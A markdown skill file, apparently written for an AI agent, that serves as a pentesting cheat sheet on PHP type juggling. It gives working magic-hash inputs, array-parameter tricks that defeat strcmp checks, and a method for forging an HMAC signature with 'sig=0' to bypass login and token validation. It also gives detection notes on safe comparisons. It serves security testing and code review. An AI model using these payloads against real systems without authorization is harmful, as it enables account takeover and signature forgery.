---
name: type-juggling
description: "PHP type juggling testing. Use when a loose comparison (==) checks an attacker-controlled value against a hash/token/secret (login, HMAC, API key, password check)."
metadata:
  user-invocable: "true"
---

# Type Juggling

## Shortcut
If PHP compares your input with `==`/`!=` (not `===`), exploit loose typing. Magic-hash: send a value whose hash is `0e[digits]` so it loose-equals another `0e...` hash (or `0`). Array trick: send the param as an array so `strcmp`/hash returns NULL. For HMAC/token checks, aim to make both sides evaluate to `0`.

## Detection
- Source review: `==`/`!=` comparing a request value to a hash/secret/token = candidate.
- Black-box: for a hash/token param, submit a known `0e`-magic value (`240610708`) or `param[]=` (array) and watch for an auth bypass.
- False positives: `===`/`!==` or `hash_equals()` are safe. A 200 that still says "invalid" isn't a bypass — confirm the comparison passed.

## Payloads
Magic hashes (loose-equal because both -> `0e...` == 0):
```
md5("240610708")  == md5("QNKCDZO")    # both 0e...
sha1("aaroZmOk")  == sha1("aaK1STfY")
# submit one of these as the "secret"/token value when the stored one is also 0e-type
```
Common `== true`/`== 0` coercions to abuse:
```
"0e1234" == "0e9999"   -> true      # magic-hash collision
"abc"    == 0          -> true      (PHP < 8)
param[]=  (array)      -> strcmp()/md5() return NULL -> NULL == false
0 == "any-non-numeric-string"       -> true (PHP < 8)
```
HMAC bypass: if `hmac($data) == $sig` with controllable `$data`, brute a `$data` whose HMAC is `0e[0-9]+`, then send `sig=0`.

## Bypasses
- PHP 8 fixed string<->int coercion, so magic hashes against *integers* no longer work — but `0e...`==`0e...` string collisions and array/NULL tricks may still apply depending on code.
- `strcmp($a,$b)==0` with `a[]=` -> NULL==0 -> true (PHP < 8).

## Escalation & Impact
- Auth bypass / signature bypass -> log in or forge signed data without the secret -> ATO or integrity break.
- Demonstrate by passing the check (login, token validation) with a value you shouldn't be able to supply.

## Tools
- [magic hash lists](https://github.com/spaze/hashes) (md5/sha1/sha256 `0e` values), Burp Repeater.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Type%20Juggling
- https://github.com/spaze/hashes
